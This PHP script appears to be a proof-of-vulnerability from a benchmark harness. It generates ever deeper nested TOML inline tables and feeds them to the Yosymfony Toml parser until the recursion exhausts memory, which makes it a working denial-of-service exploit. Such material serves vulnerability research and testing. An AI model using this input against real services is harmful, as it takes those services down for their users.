<?php
declare(strict_types=1);
/* PoV: toml / nested_inline_table — n nested inline tables `a = {k1 = {k2 = { … }}}` with distinct keys — parseInlineTable->parseKeyValue->parseInlineTable recursion
 * Amplifier: n nested inline tables `a = {k1 = {k2 = { … }}}` with distinct keys — parseInlineTable->parseKeyValue->parseInlineTable recursion
 * Expected terminal signal: out-of-memory.
 *   composer install && php instances/02-nested-inline-table/pov/main.php
 */
require __DIR__ . '/../../../vendor/autoload.php';

function generate(int $n): string {
    $open = '';
    for ($i = 1; $i <= $n; $i++) { $open .= '{k' . $i . ' = '; }
    return 'a = ' . $open . '1' . str_repeat('}', $n) . "\n";
}

function consume(string $data): void {
    \Yosymfony\Toml\Toml::parse($data);
}

/* --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) --- */
function pov_bounded(\Throwable $e): string {
    $lines = explode("\n", $e->getMessage() . "\n" . $e->getTraceAsString());
    if (count($lines) > 40) { $lines = array_slice($lines, 0, 40); }
    return implode("\n", $lines);
}
function pov_escalate(callable $generate, callable $consume): void {
    // 60s watchdog via pcntl if available; a hard fatal (OOM / stack) aborts uncaught.
    if (function_exists('pcntl_async_signals') && function_exists('pcntl_alarm')) {
        pcntl_async_signals(true);
        pcntl_signal(SIGALRM, function () {
            echo "timeout reached\n";
            flush();
            exit(3);
        });
        pcntl_alarm(60);
    }
    $level = 1;
    while (true) {
        echo "input at level {$level} started\n"; flush();
        $t0 = hrtime(true);
        $data = $generate($level);
        $genUs = intdiv(hrtime(true) - $t0, 1000);
        $t1 = hrtime(true);
        try {
            $consume($data);
            $loadUs = intdiv(hrtime(true) - $t1, 1000);
            $bytes = strlen($data);
            echo "input at level {$level} is {$bytes} bytes, generated in {$genUs}ms and consumed in {$loadUs}ms\n";
        } catch (\Throwable $e) {
            // benign per-level domain error (a guard): report and continue
            echo "--- other exception stacktrace started here --- \n";
            echo "at input level {$level} (consumption)\n";
            echo pov_bounded($e) . "\n";
            echo "--- other exception stacktrace ends here --- \n";
        }
        flush();
        $level *= 2;
    }
}

pov_escalate('generate', 'consume');
